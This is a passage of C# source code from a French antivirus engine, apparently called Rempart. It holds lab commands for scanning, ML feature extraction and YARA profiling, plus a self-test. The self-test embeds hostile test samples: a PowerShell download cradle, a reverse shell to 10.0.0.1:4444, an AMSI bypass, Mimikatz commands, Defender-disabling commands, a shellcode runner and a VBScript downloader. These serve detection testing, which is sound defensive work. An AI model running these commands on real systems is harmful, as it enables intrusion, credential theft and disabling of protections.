        var roots = new[] { Environment.SystemDirectory, Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles) };
        foreach (string root in roots)
        {
            IEnumerable<string> candidates;
            try
            {
                candidates = Directory.EnumerateFiles(root, "*.*", new EnumerationOptions { RecurseSubdirectories = true, IgnoreInaccessible = true })
                    .Where(f => f.EndsWith(".dll", StringComparison.OrdinalIgnoreCase) || f.EndsWith(".exe", StringComparison.OrdinalIgnoreCase));
            }
            catch
            {
                continue;
            }

            foreach (string file in candidates)
            {
                byte[] data;
                try
                {
                    if (new FileInfo(file).Length > 40 * 1024 * 1024)
                    {
                        continue;
                    }

                    data = File.ReadAllBytes(file);
                }
                catch
                {
                    continue;
                }

                files++;
                if (Behavior.ShellcodeSignatures.Find(data) is { } name)
                {
                    hits++;
                    Console.WriteLine($"  CORRESPONDANCE : {file} -> {name}");
                }
            }
        }

        Console.WriteLine($"{files} programmes et bibliothèques légitimes analysés : {hits} correspondance(s).");
        return hits > 0 ? 1 : 0;
    }

    [DllImport("kernel32.dll")]
    private static extern uint GetCurrentThreadId();

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern IntPtr CreateThread(IntPtr attributes, UIntPtr stackSize, IntPtr startAddress, IntPtr parameter, uint flags, out uint threadId);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern IntPtr VirtualAlloc(IntPtr lpAddress, UIntPtr dwSize, uint flAllocationType, uint flProtect);

    [DllImport("kernel32.dll", SetLastError = true)]
    [return: MarshalAs(UnmanagedType.Bool)]
    private static extern bool VirtualFree(IntPtr lpAddress, UIntPtr dwSize, uint dwFreeType);

    /// <summary>
    /// Caractéristiques EMBER2024 (cerveau de Rempart) de chaque fichier d'une liste (un chemin par ligne) :
    /// n lignes de 2 568 float32, une ligne de NaN si le fichier est illisible. Sert à vérifier que Rempart
    /// calcule exactement les mêmes nombres que l'outil des chercheurs (E:\RempartLab\ml\outils\ml_ref.py).
    /// </summary>
    /// <summary>
    /// Contenu d'une boîte (.zip, .iso, .img, .msi, .cab) tel que le moteur le lit : empreinte SHA-256, taille, chemin.
    /// Avec un dossier de sortie, les flux bruts d'un .msi y sont écrits (pour comparer avec expand.exe).
    /// </summary>
    public static int Box(string path, string? rawDir)
    {
        Console.OutputEncoding = Encoding.UTF8;
        using var fs = File.OpenRead(path);
        if (rawDir is not null)
        {
            Directory.CreateDirectory(rawDir);
            foreach (var (name, data) in Rempart.Core.Engine.Containers.ContainerReader.RawStreams(fs))
            {
                string safe = string.Concat(name.Select(c => c < 0x20 || Path.GetInvalidFileNameChars().Contains(c) ? '_' : c));
                File.WriteAllBytes(Path.Combine(rawDir, safe), data);
                Console.WriteLine($"{data.Length,10} {safe}");
            }

            return 0;
        }

        var watch = Stopwatch.StartNew();
        using var box = Rempart.Core.Engine.Containers.ContainerReader.Open(fs);
        if (box is null)
        {
            Console.WriteLine("Boîte non reconnue.");
            return 1;
        }

        Console.WriteLine($"Format : {box.Format}");
        int count = 0;
        int failed = 0;
        long bytes = 0;
        foreach (var entry in box.Entries)
        {
            count++;
            try
            {
                byte[] data = entry.Read();
                bytes += data.Length;
                string hash = Convert.ToHexString(System.Security.Cryptography.SHA256.HashData(data)).ToLowerInvariant();
                Console.WriteLine($"{hash} {data.Length,10} {entry.FullName}{(data.Length != entry.Length ? $"  (taille annoncée {entry.Length})" : "")}");
            }
            catch (Exception ex)
            {
                failed++;
                Console.WriteLine($"{"ÉCHEC",-64} {entry.Length,10} {entry.FullName} : {ex.Message}");
            }
        }

        Console.WriteLine($"{count} fichier(s), {failed} échec(s), {bytes / 1048576.0:F1} Mo en {watch.Elapsed.TotalSeconds:F2} s");
        return failed == 0 ? 0 : 1;
    }

    /// <summary>Outil du labo : ce que Rempart lit dans les installateurs Inno Setup d'un dossier (une ligne par installateur, puis le détail).</summary>
    public static int InnoCards(string folder, string? details, int part, int parts)
    {
        Console.OutputEncoding = Encoding.UTF8;
        var all = File.Exists(folder) ? [folder] : Directory.EnumerateFiles(folder, "*.exe", SearchOption.AllDirectories).Order(StringComparer.OrdinalIgnoreCase).ToList();
        using var writer = details is null ? null : new StreamWriter(details);
        for (int i = part; i < all.Count; i += parts)
        {
            var watch = Stopwatch.StartNew();
            try
            {
                using var stream = File.OpenRead(all[i]);
                if (Rempart.Core.Engine.Containers.ContainerReader.InnoCard(stream) is not { } card)
                {
                    continue;
                }

                Console.WriteLine($"{card.Version}\t{card.Loader}\t{card.Engine}\t{(card.Genuine ? "vrai" : "inconnu")}\t{(card.Complete ? "complet" : "partiel")}{(card.Closed ? "" : " ouvert")}\t{card.Files}\t" +
                                  $"{card.Failures.Count}\t{card.Commands.Count}\t{card.AutoStarts.Count}\t{card.Code.Count}\t{watch.ElapsedMilliseconds}\t{stream.Length}\t{all[i]}");
                writer?.WriteLine("=== " + all[i]);
                foreach (string line in card.Failures.Take(5).Select(f => "ÉCHEC " + f).Concat(card.Commands.Select(c => $"COMMANDE {c.Origin} : {c.CommandLine}"))
                             .Concat(card.AutoStarts.Select(c => $"DÉMARRAGE {c.Origin} : {c.CommandLine}")).Concat(card.Names.Take(30).Select(n => "FICHIER " + n))
                             .Concat(card.Code.Select(c => "TEXTE " + c)))
                {
                    writer?.WriteLine(line.ReplaceLineEndings(" "));
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine($"ILLISIBLE\t{ex.Message}\t{all[i]}");
            }
        }

        return 0;
    }

    /// <summary>
    /// Outil du labo : mesures de tous les programmes d'un dossier, y compris ceux rangés dans les archives et les installateurs (lus en
    /// mémoire, rien n'est extrait ni lancé). Un même fichier n'est compté qu'une fois. À côté des mesures, un tableau : empreinte, taille,
    /// profondeur, chemin.
    /// </summary>
    public static int MlBoxFeatures(string folder, string outFile, int part, int parts)
    {
        const long Largest = 104_857_600; // limite du modèle
        var seen = new HashSet<string>(StringComparer.Ordinal);
        var watch = Stopwatch.StartNew();
        int count = 0, files = 0;
        using var output = File.Create(outFile);
        using var table = new StreamWriter(outFile + ".tsv");

        void Visit(Stream stream, long length, string name, int depth)
        {
            Span<byte> head = stackalloc byte[8];
            stream.Position = 0;
            int read = stream.ReadAtLeast(head, 8, throwOnEndOfStream: false);
            stream.Position = 0;
            if (read >= 2 && head[0] == 'M' && head[1] == 'Z')
            {
                if (length > Largest)
                {
                    return;
                }

                byte[] data = new byte[length];
                stream.ReadExactly(data);
                string sha = Convert.ToHexStringLower(System.Security.Cryptography.SHA256.HashData(data));
                if (!seen.Add(sha))
                {
                    return;
                }

                float[] vector = Rempart.Core.Engine.Ml.EmberFeatures.Extract(data);
                if (vector[2] != 0)
                {
                    output.Write(MemoryMarshal.AsBytes(vector.AsSpan()));
                    table.WriteLine($"{sha}\t{length}\t{depth}\t{name}");
                    count++;
                }

                stream = new MemoryStream(data, writable: false); // un installateur est un programme qui en contient d'autres
            }

            if (depth >= 3 || Rempart.Core.Engine.Containers.ContainerReader.Open(stream) is not { } box)
            {
                return;
            }

            using (box)
            {
                foreach (var entry in box.Entries)
                {
                    if (entry.Length is < 1024 or > Largest)
                    {
                        continue;
                    }

                    try
                    {
                        using var inner = new MemoryStream(entry.Read(), writable: false);
                        Visit(inner, inner.Length, name + " » " + entry.FullName, depth + 1);
                    }
                    catch (Exception ex) when (ex is not OutOfMemoryException)
                    {
                        // entrée illisible ou protégée
                    }
                }
            }
        }

        var all = Directory.EnumerateFiles(folder, "*", SearchOption.AllDirectories).Order(StringComparer.OrdinalIgnoreCase).ToList();
        for (int i = part % parts; i < all.Count; i += parts)
        {
            try
            {
                using var stream = File.OpenRead(all[i]);
                Visit(stream, stream.Length, all[i], 0);
                files++;
            }
            catch (Exception ex)
            {
                Console.Error.WriteLine($"échec {all[i]} : {ex.Message}");
            }
        }

        Console.WriteLine($"{count} programme(s) différents dans {files} fichier(s), {watch.Elapsed.TotalSeconds:F0} s : {outFile}");
        return 0;
    }

    public static int MlFeatures(string listFile, string outFile)
    {
        string[] paths = [.. File.ReadAllLines(listFile).Select(l => l.Trim()).Where(l => l.Length > 0)];
        var watch = Stopwatch.StartNew();
        int ok = 0;
        int threads = int.TryParse(Environment.GetEnvironmentVariable("REMPART_ML_THREADS"), out int n) && n > 0 ? n : 1;
        using (FileStream output = File.Create(outFile))
        {
            // Par paquets : extraits en parallèle (REMPART_ML_THREADS), écrits dans l'ordre de la liste.
            const int batch = 256;
            var vectors = new float[batch][];
            for (int start = 0; start < paths.Length; start += batch)
            {
                int count = Math.Min(batch, paths.Length - start);
                Parallel.For(0, count, new ParallelOptions { MaxDegreeOfParallelism = threads }, k =>
                {
                    string path = paths[start + k];
                    float[] vector;
                    try
                    {
                        vector = Rempart.Core.Engine.Ml.EmberFeatures.Extract(File.ReadAllBytes(path));
                        Interlocked.Increment(ref ok);
                        if (Environment.GetEnvironmentVariable("REMPART_ML_DEBUG") == "1" && Rempart.Core.Engine.Ml.EmberFeatures.LastSignatureError is { } error)
                        {
                            Console.Error.WriteLine($"signature illisible {path} : {error}");
                        }
                    }
                    catch (Exception ex) when (ex is IOException or UnauthorizedAccessException or ArgumentException)
                    {
                        Console.Error.WriteLine($"échec {path} : {ex.Message}");
                        vector = new float[Rempart.Core.Engine.Ml.EmberFeatures.Dim];
                        Array.Fill(vector, float.NaN);
                    }

                    vectors[k] = vector;
                });
                for (int k = 0; k < count; k++)
                {
                    output.Write(MemoryMarshal.AsBytes(vectors[k].AsSpan()));
                }
            }
        }

        Console.WriteLine($"{ok}/{paths.Length} vecteurs en {watch.Elapsed.TotalSeconds:F1} s : {outFile}");
        return 0;
    }

    /// <summary>
    /// Score du cerveau (modèle LightGBM texte) pour des vecteurs déjà calculés (.bin de float32) ou une liste de
    /// fichiers : une ligne « probabilité score_brut » par entrée (format aller-retour, pour comparer avec Python).
    /// Avec --explain (liste de fichiers), les 6 caractéristiques qui ont le plus pesé.
    /// </summary>
    public static int MlScore(string input, string modelFile, string outFile, bool explain)
    {
        var model = Rempart.Core.Engine.Ml.EmberModel.Load(modelFile);
        int dim = Rempart.Core.Engine.Ml.EmberFeatures.Dim;
        var watch = Stopwatch.StartNew();
        var lines = new List<string>();
        var contributions = new double[model.FeatureCount];
        if (input.EndsWith(".bin", StringComparison.OrdinalIgnoreCase))
        {
            float[] all = MemoryMarshal.Cast<byte, float>(File.ReadAllBytes(input)).ToArray();
            for (int row = 0; row + dim <= all.Length; row += dim)
            {
                double raw = model.PredictRaw(all.AsSpan(row, dim));
                lines.Add(string.Create(System.Globalization.CultureInfo.InvariantCulture, $"{model.Sigmoid(raw):R} {raw:R}"));
            }
        }
        else
        {
            foreach (string path in File.ReadAllLines(input).Select(l => l.Trim()).Where(l => l.Length > 0))
            {
                float[] vector = Rempart.Core.Engine.Ml.EmberFeatures.Extract(File.ReadAllBytes(path));
                double raw = model.PredictRaw(vector);
                lines.Add(string.Create(System.Globalization.CultureInfo.InvariantCulture, $"{model.Sigmoid(raw):R} {raw:R} {path}"));
                if (explain)
                {
                    model.Explain(vector, contributions);
                    bool malicious = raw > 0;
                    foreach (var reason in Rempart.Core.Engine.Ml.EmberExplainer.Explain(File.ReadAllBytes(path), vector, contributions,
                                 towardMalicious: malicious))
                    {
                        lines.Add(string.Create(System.Globalization.CultureInfo.InvariantCulture,
                            $"    {(malicious ? "+" : "-")}{reason.Weight:0.00} {reason.Text}"));
                    }
                }
            }
        }

        File.WriteAllLines(outFile, lines);
        Console.WriteLine($"{lines.Count} lignes en {watch.Elapsed.TotalSeconds:F1} s ({model.TreeCount} arbres) : {outFile}");
        return 0;
    }

    public static int YaraStats(string? profileFile)
    {
        Console.OutputEncoding = Encoding.UTF8;
        var dirs = SignatureDirectories();
        var sw = Stopwatch.StartNew();
        var yara = YaraEngine.LoadFromDirectories(dirs, m => Console.WriteLine(m));
        if (profileFile is not null)
        {
            byte[] data = File.ReadAllBytes(profileFile);
            if (data.Length > 16 * 1024 * 1024)
            {
                Array.Resize(ref data, 16 * 1024 * 1024);
            }

            var t = Stopwatch.StartNew();
            YaraEngine.RegexProfile = new Dictionary<int, (long Ticks, int Calls)>();
            var findings = yara.Scan(data, data.Length, data.Length, null, FileKind.PE);
            Console.WriteLine($"Analyse YARA de {Path.GetFileName(profileFile)} ({data.Length / 1048576.0:F1} Mo) : {t.ElapsedMilliseconds} ms, {findings.Count} règle(s)");
            foreach (var (index, (ticks, calls)) in YaraEngine.RegexProfile.OrderByDescending(p => p.Value.Ticks).Take(15))
            {
                var (rule, id) = yara.DescribeString(index);
                Console.WriteLine($"   expression régulière : {ticks * 1000.0 / Stopwatch.Frequency,8:F1} ms, {calls,7} vérifications  {rule} {id}");
            }

            YaraEngine.RegexProfile = null;
            t.Restart();
            var profile = yara.ProfileAtoms(data);
            Console.WriteLine($"Passage seul de l'automate : {t.ElapsedMilliseconds} ms");
            foreach (var (rule, id, atom, hits) in profile)
            {
                Console.WriteLine($"   {hits,9} × {atom,-26} {rule} {id}");
            }

            return 0;
        }
        Console.WriteLine($"Dossiers : {string.Join(" ; ", dirs.Where(Directory.Exists))}");
        Console.WriteLine($"Chargement : {sw.Elapsed.TotalSeconds:F2} s — mémoire gérée : {GC.GetTotalMemory(true) / 1048576.0:F0} Mo");
        var patterns = yara.Rules.SelectMany(r => r.Strings).Where(s => s.Regex is not null).ToList();
        Console.WriteLine($"Expressions régulières : {patterns.Count}, dont {patterns.Count(s => s.Regex!.Ready)} prête(s)");
        if (Environment.GetEnvironmentVariable("REMPART_YARA_ALL") == "1")
        {
            patterns.ForEach(s => s.Regex!.Get());
            Console.WriteLine($"Toutes prêtes : {GC.GetTotalMemory(true) / 1048576.0:F0} Mo");
        }

        Console.WriteLine($"Règles actives : {yara.RuleCount} · ignorées : {yara.SkippedCount}");
        foreach (var (reason, count) in yara.SkipReasons.OrderByDescending(p => p.Value).Take(15))
        {
            Console.WriteLine($"   {count,6} × {reason}");
        }

        foreach (var group in yara.Rules.Where(r => !r.IsPrivate).GroupBy(r => r.Category).OrderByDescending(g => g.Count()))
        {
            Console.WriteLine($"   {group.Key,-12} {group.Count(),6} règles (score moyen {group.Average(r => r.Score):F0})");
        }

        return 0;
    }

    /// <summary>
    /// Tableau des scores de chaque fichier analysé (empreinte, score final, score brut…), pour le contrôle de non-régression
    /// des règles (scripts\marge-sains.ps1) : séparateur tabulation, une ligne par fichier.
    /// </summary>
    public static string? ScoresOut { get; set; }
    /// <summary>Part à analyser (« 2/6 »), pour plusieurs analyses côte à côte.</summary>
    public static string? Shard { get; set; }

    public static int Scan(string target, bool allFiles)
    {
        Console.OutputEncoding = Encoding.UTF8;
        var engine = CreateEngine();
        var (maliciousThreshold, suspiciousThreshold) = new AppSettings { Sensitivity = Sensitivity }.Thresholds;
        var options = new ScanOptions
        {
            UseCache = false, MaliciousThreshold = maliciousThreshold, SuspiciousThreshold = suspiciousThreshold,
            OpenInstalledPackages = Environment.GetEnvironmentVariable("REMPART_OPEN_PACKAGES") == "1"
        };
        if (Environment.GetEnvironmentVariable("REMPART_AU_LANCEMENT") == "1")
        {
            options = options.ForLaunch(); // mesure de l'attente d'un programme que l'on vient de lancer
        }

        var files = new List<string>();
        if (target.StartsWith('@') && File.Exists(target[1..]))
        {
            // Liste de fichiers (un chemin par ligne) : mesures sur un ensemble choisi (programmes sains du PC…).
            files.AddRange(File.ReadAllLines(target[1..]).Select(l => l.Trim()).Where(l => l.Length > 0 && File.Exists(l)));
        }
        else if (File.Exists(target))
        {
            files.Add(Path.GetFullPath(target));
        }
        else if (Directory.Exists(target))
        {
            // Comme l'analyse complète : seuls les types à risque, sauf avec --all.
            files.AddRange(Directory.EnumerateFiles(target, "*", new EnumerationOptions { RecurseSubdirectories = true, IgnoreInaccessible = true })
                .Where(f => allFiles || FileTypeDetector.IsInteresting(f)));
        }
        else
        {
            Console.Error.WriteLine($"Introuvable : {target}");
            return 2;
        }

        if (FileLimit > 0 && files.Count > FileLimit)
        {
            files = files.Take(FileLimit).ToList();
        }

        // « --shard 2/6 » : la 2e part sur 6 de la même liste (plusieurs analyses côte à côte, chaque fichier vu une seule fois).
        if (Shard?.Split('/') is [var partText, var ofText] && int.TryParse(partText, out int part) && int.TryParse(ofText, out int of) && part >= 1 && part <= of)
        {
            files = files.Where((_, i) => i % of == part - 1).ToList();
        }

        if (files.Count > 1)
        {
            MemoryTrim.Watch(Environment.GetEnvironmentVariable("REMPART_MEMOIRE") is { Length: > 0 } ? Console.WriteLine : null);
        }

        var sw = Stopwatch.StartNew();
        int threats = 0;
        long bytes = 0;
        var slowest = new List<(double Ms, long Size, string Path)>();
        var yaraHits = new Dictionary<string, (int Count, string Example)>(StringComparer.Ordinal);
        var brainHits = new Dictionary<string, (int Count, string Example)>(StringComparer.Ordinal);
        int brainJudged = 0;
        var scores = new List<ScanResult>();
        using var table = ScoresOut is null ? null : new StreamWriter(ScoresOut, append: false, new UTF8Encoding(false));
        table?.WriteLine("#sha256\tfinal\tbrut\tconfiance\tverdict\tindices\tchemin");
        foreach (string file in files)
        {
            var one = Stopwatch.StartNew();
            var r = engine.ScanFile(file, options);
            double ms = one.Elapsed.TotalMilliseconds;
            long size = r.Size;
            bytes += size;
            slowest.Add((ms, size, file));
            if (table is not null)
            {
                string clues = string.Join(",", r.Findings.Take(4).Select(f => $"{f.RuleId}:{f.Score}"));
                table.WriteLine($"{r.Sha256 ?? "-"}\t{r.Score}\t{r.RawScore}\t{r.Trust}\t{r.Verdict}\t{clues}\t{file}");
            }

            if (r.Score > 0 || r.RawScore > 0)
            {
                r.Findings = r.Findings.Take(4).ToList();
                scores.Add(r);
            }
            foreach (var f in r.Findings.Where(f => f.RuleId.StartsWith("YARA.", StringComparison.Ordinal)))
            {
                yaraHits[f.RuleId] = yaraHits.TryGetValue(f.RuleId, out var h) ? (h.Count + 1, h.Example) : (1, file);
            }

            if (r.BrainProbability is not null)
            {
                brainJudged++;
            }

            foreach (var f in r.Findings.Where(f => f.RuleId == Rempart.Core.Engine.Ml.ProgramBrain.RuleId))
            {
                string key = $"{f.Name} (+{f.Score}) → {r.Verdict}";
                brainHits[key] = brainHits.TryGetValue(key, out var h) ? (h.Count + 1, h.Example) : (1, file);
            }
            if (files.Count == 1 || r.IsThreat || r.Error is not null)
            {
                Print(r);
            }

            if (r.IsThreat)
            {
                threats++;
            }
        }

        Console.WriteLine();
        Console.WriteLine($"{files.Count} fichier(s) analysé(s) en {sw.Elapsed.TotalSeconds:F1} s ({bytes / 1048576.0:F0} Mo, " +
                          $"{bytes / 1048576.0 / Math.Max(0.001, sw.Elapsed.TotalSeconds):F1} Mo/s) — {threats} menace(s) / élément(s) suspect(s).");
        if (Environment.GetEnvironmentVariable("REMPART_MEMOIRE") is { Length: > 0 } memoryReport)
        {
            // Mesure : mémoire encore utilisée, et expressions des règles YARA réellement préparées pendant l'analyse.
            var ready = engine.Yara.Rules.SelectMany(r => r.Strings.Where(s => s.Regex is { Ready: true }).Select(s => $"{r.Name} {s.Id}")).ToList();
            long managed = GC.GetTotalMemory(true);
            using var self = Process.GetCurrentProcess();
            long before = self.PrivateMemorySize64;
            MemoryTrim.AfterLoading();
            self.Refresh();
            Console.WriteLine($"Mémoire gérée : {managed / 1048576.0:F0} Mo ; du programme : {before / 1048576.0:F0} puis {self.PrivateMemorySize64 / 1048576.0:F0} Mo ; expressions prêtes : {ready.Count}");
            File.WriteAllLines(memoryReport + "." + Environment.ProcessId + ".txt", ready);
        }

        if (files.Count > 1)
        {
            Console.WriteLine("Fichiers les plus longs à analyser :");
            foreach (var (ms, size, path) in slowest.OrderByDescending(s => s.Ms).Take(12))
            {
                Console.WriteLine($"   {ms,8:F0} ms  {size / 1048576.0,7:F1} Mo  {path}");
            }
        }

        if (engine.Brain.IsLoaded)
        {
            Console.WriteLine($"Modèle de détection : {brainJudged} programme(s) jugé(s) ; avis donnés (et verdict final du fichier) :");
            foreach (var (key, (count, example)) in brainHits.OrderByDescending(p => p.Value.Count))
            {
                Console.WriteLine($"   {count,5} × {key}   ex. {example}");
            }
        }

        if (files.Count > 1)
        {
            // Marge : score le plus haut atteint par un fichier, signalé ou non, avant et après les réductions de confiance.
            Console.WriteLine($"Seuils : suspect {suspiciousThreshold}, malveillant {maliciousThreshold}. " +
                              $"Fichiers avec un score : {scores.Count(s => s.Score > 0)} (final), {scores.Count(s => s.RawScore > 0)} (brut).");
            foreach (int floor in new[] { 20, 30, 40, 45, 50, 80 })
            {
                Console.WriteLine($"   score final ≥ {floor,2} : {scores.Count(s => s.Score >= floor),6}    score brut ≥ {floor,2} : {scores.Count(s => s.RawScore >= floor),6}");
            }

            foreach (var (title, key) in new (string, Func<ScanResult, int>)[] { ("finaux", s => s.Score), ("bruts", s => s.RawScore) })
            {
                Console.WriteLine($"Scores {title} les plus hauts :");
                foreach (var s in scores.OrderByDescending(key).ThenByDescending(s => s.RawScore).Take(12))
                {
                    string clues = string.Join(", ", s.Findings.Select(f => $"{f.RuleId} {f.Score}"));
                    Console.WriteLine($"   final {s.Score,3}  brut {s.RawScore,3}  {s.Trust,-10} {s.Path}");
                    Console.WriteLine($"            {clues}");
                }
            }
        }

        if (yaraHits.Count > 0)
        {
            Console.WriteLine("Règles YARA déclenchées (y compris sur des fichiers finalement sains) :");
            foreach (var (rule, (count, example)) in yaraHits.OrderByDescending(p => p.Value.Count))
            {
                Console.WriteLine($"   {count,5} × {rule}   ex. {example}");
            }
        }
        return threats > 0 ? 1 : 0;
    }

    private static void Print(ScanResult r)
    {
        var color = r.Verdict switch
        {
            Verdict.Malicious => ConsoleColor.Red,
            Verdict.Suspicious => ConsoleColor.Yellow,
            _ => ConsoleColor.Green
        };
        Console.ForegroundColor = color;
        Console.Write($"[{r.Verdict,-10}] ");
        Console.ResetColor();
        Console.WriteLine($"{r.DisplayPath}");
        Console.WriteLine($"             score {r.Score}/100 · type {r.Kind} · confiance {r.Trust}{(r.Signer is null ? "" : $" ({r.Signer})")} · {r.DurationMs:F0} ms");
        if (r.ThreatName is not null)
        {
            Console.WriteLine($"             menace : {r.ThreatName}");
        }

        if (r.Error is not null)
        {
            Console.WriteLine($"             erreur : {r.Error}");
        }

        if (r.SkipReason is not null)
        {
            Console.WriteLine($"             ignoré : {r.SkipReason}");
        }

        foreach (var f in r.Findings)
        {
            Console.WriteLine($"               · {f}");
        }
    }

    // ------------------------------------------------------------------ Auto-test

    /// <summary>Assemble une chaîne à l'exécution (évite que nos binaires contiennent des motifs sensibles contigus).</summary>
    private static string S(params string[] parts) => string.Concat(parts);

    public static int SelfTest()
    {
        Console.OutputEncoding = Encoding.UTF8;
        var engine = CreateEngine();
        var options = new ScanOptions { UseCache = false };
        int failures = 0;

        void Check(string name, Verdict actual, int score, Func<Verdict, bool> expectation, string expected)
        {
            bool ok = expectation(actual);
            if (!ok)
            {
                failures++;
            }

            Console.ForegroundColor = ok ? ConsoleColor.Green : ConsoleColor.Red;
            Console.Write(ok ? "  RÉUSSI " : "  ÉCHEC  ");
            Console.ResetColor();
            Console.WriteLine($"{name,-58} → {actual} ({score}/100), attendu : {expected}");
        }

        void Buffer(string name, string content, string virtualName, Func<Verdict, bool> expectation, string expected)
        {
            var r = engine.ScanBuffer(Encoding.UTF8.GetBytes(content), virtualName, options);
            Check(name, r.Verdict, r.Score, expectation, expected);
            if (!expectation(r.Verdict))
            {
                foreach (var f in r.Findings)
                {
                    Console.WriteLine($"             · {f}");
                }
            }
        }

        void Command(string name, string image, string cmd, string? parent, Func<Verdict, bool> expectation, string expected)
        {
            var a = CommandLineAnalyzer.Analyze(engine.Rules, image, cmd, parent);
            var v = a.Score >= options.MaliciousThreshold ? Verdict.Malicious : a.Score >= options.SuspiciousThreshold ? Verdict.Suspicious : Verdict.Clean;
            Check(name, v, a.Score, expectation, expected);
        }

        static bool Malicious(Verdict v) => v == Verdict.Malicious;
        static bool AtLeastSuspicious(Verdict v) => v != Verdict.Clean;
        static bool Clean(Verdict v) => v == Verdict.Clean;

        Console.WriteLine($"Rempart — auto-test du moteur ({engine.Rules.Rules.Count} règles, {engine.Signatures.Count} signature(s) d'empreintes)");
        Console.WriteLine();

        string testFile = string.Join("-", "REMPART", "ANTIVIRUS", "TEST", "FILE", "7F3A9C");
        Buffer("Fichier de test Rempart", testFile, "test.txt", Malicious, "Malicious");

        string eicar = S(@"X5O!P%@AP[4\PZX54(P^)7CC)7}$", "EICAR-STANDARD-", "ANTIVIRUS-TEST-FILE!$H+H*");
        Buffer("Fichier de test EICAR (68 octets)", eicar, "eicar.com", Malicious, "Malicious");

        Buffer("Script PowerShell ordinaire", "Get-ChildItem C:\\Temp | Where-Object Length -gt 1MB | Sort-Object Name\n", "clean.ps1", Clean, "Clean");
        Buffer("Fichier texte ordinaire", "Liste de courses : pain, lait, oeufs, pommes.\n", "notes.txt", Clean, "Clean");

        string cradle = S("IE", "X (New-Object Net.Web", "Client).Download", "String('http://exemple.invalid/a.ps1')");
        Buffer("Téléchargement + exécution en mémoire (PowerShell)", cradle, "dl.ps1", AtLeastSuspicious, "Suspicious ou Malicious");

        string revshell = S("$c = New-Object System.Net.Sockets.TCP", "Client('10.0.0.1',4444);$s = $c.Get", "Stream();",
            "[byte[]]$b = 0..65535|%{0};while(($i = $s.Read($b, 0, $b.Length)) -ne 0){$d = (New-Object Text.ASCIIEncoding).GetString($b,0,$i);",
            "$o = (ie", "x $d 2>&1 | Out-String );}");
        Buffer("Shell inversé PowerShell", revshell, "rs.ps1", Malicious, "Malicious");

        string amsi = S("[Ref].Assembly.GetType('System.Management.Automation.Amsi", "Utils').GetField('amsi", "Init", "Failed','NonPublic,Static').SetValue($null,$true)");
        Buffer("Contournement AMSI", amsi, "bypass.ps1", Malicious, "Malicious");

        string mimi = S("privilege", "::debug\nseku", "rlsa::logon", "passwords\nexit");
        Buffer("Commandes Mimikatz", mimi, "m.ps1", Malicious, "Malicious");
        Buffer("Fichier de test EICAR enregistré en .txt", eicar, "eicar.txt", Malicious, "Malicious");
        // Un rapport ou un journal qui CITE une attaque n'est pas une attaque (journal de Rempart, notes, rapport d'incident).
        string report = "Rapport du test T1053.005 - commande observée : cmd /c powershell -Command I" +
            S("EX([System.Text.Encoding]::ASCII.GetString([System.Convert]::From", "Base64String((Get-ItemProperty HKCU:\\SOFTWARE\\X).test)))\n") +
            mimi + "\n" + amsi + "\n";
        Buffer("Rapport texte citant des commandes d'attaque (.txt)", report, "RAPPORT.txt", Clean, "Clean (faux positif corrigé)");
        Buffer("Journal de Rempart citant des commandes d'attaque (.jsonl)", "{\"title\":\"Bloqué\",\"detail\":\"" + report.Replace("\\", "\\\\").Replace("\"", "'").Replace("\n", " ") + "\"}\n",
            "activity-20261201.jsonl", Clean, "Clean (faux positif corrigé)");
        // …mais le même texte EN COURS D'EXÉCUTION est un script, quel que soit le nom de son fichier.
        {
            var executed = engine.ScanBuffer(Encoding.UTF8.GetBytes(mimi), "memoire.txt", options, executed: true);
            Check("Texte .txt EXÉCUTÉ (contenu transmis par AMSI)", executed.Verdict, executed.Score, Malicious, "Malicious");
            string scriptName = Rempart.Service.Shields.ScriptShield.VirtualName("VBScript", @"C:\Users\Bob\notes.txt");
            Truth("Script VBScript lancé depuis un fichier .txt", scriptName.EndsWith(".vbs", StringComparison.Ordinal), "traité comme un script");
        }

        // Le module Defender de Microsoft (chargé par Get-MpComputerStatus) contient les NOMS des réglages, sans les désactiver.
        string defenderModule = S("[bool]\n${Disable", "RealtimeMonitoring},\nif ($PSBoundParameters.ContainsKey('Disable", "RealtimeMonitoring')) { }\n");
        Buffer("Code du module Defender de Microsoft (noms des réglages)", defenderModule, "ConfigDefender.psm1", Clean, "Clean (faux positif corrigé)");
        Buffer("Désactivation de Defender (Set-MpPreference)", S("Set-MpPref", "erence -Disable", "RealtimeMonitoring $true\n"), "off.ps1", Malicious, "Malicious");
        Buffer("Désactivation de Defender (paramètres groupés)", S("$p = @{ Disable", "RealtimeMonitoring = $true }\n"), "splat.ps1", Malicious, "Malicious");
        Buffer("Désactivation de Defender (registre, sans -Name)", S("Set-ItemProperty 'HKLM:\\X' 'Disable", "AntiSpyware' 1\n"), "reg.ps1", Malicious, "Malicious");
        Buffer("Désactivation de Defender (registre)", S("reg add \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\" /v Disable", "AntiSpyware /t REG_DWORD /d 1 /f\n"),
            "off.bat", Malicious, "Malicious");

        string shellcode = S("$k = Add-Type -MemberDefinition '[Dll", "Import(\"kernel32.dll\")] public static extern IntPtr Virtual", "Alloc(IntPtr a, uint b, uint c, uint d);",
            "[DllImport(\"kernel32.dll\")] public static extern IntPtr Create", "Thread(IntPtr a, uint b, IntPtr c, IntPtr d, uint e, IntPtr f);' -Name W -PassThru");
        Buffer("Exécuteur de shellcode PowerShell", shellcode, "sc.ps1", Malicious, "Malicious");

        string vbs = S("Set o = CreateObject(\"MSXML2.XML", "HTTP\")\no.Open \"GET\", \"http://exemple.invalid/p.exe\", False\no.Send\nSet s = CreateObject(\"ADODB.Str", "eam\")\n",
            "s.SaveToFile \"p.exe\"\nCreateObject(\"WScript.Sh", "ell\").Run \"p.exe\"");
        Buffer("Téléchargeur VBScript", vbs, "dl.vbs", AtLeastSuspicious, "Suspicious ou Malicious");

        // Faux positif corrigé : un éditeur de code (VS Code, Cursor…) cite des commandes PowerShell dans son JavaScript.
        // (Reproduit ce que contiennent réellement ces fichiers : instructions d'installation « irm … | iex », cmdlets Web.)
        string editorBundle = S("const shell = require('child_process');\nconst hints = { windows: 'ir", "m https://exemple.invalid/install.ps1 | i",
            "ex', fetch: 'Invoke-Web", "Request -Uri $url -OutFile $dest' };\n",
            "class Store { getNumber(e,t){ return parseInt(this.get(e),10); } getObject(e,t){ return JSON.parse(this.get(e)); } }\n",
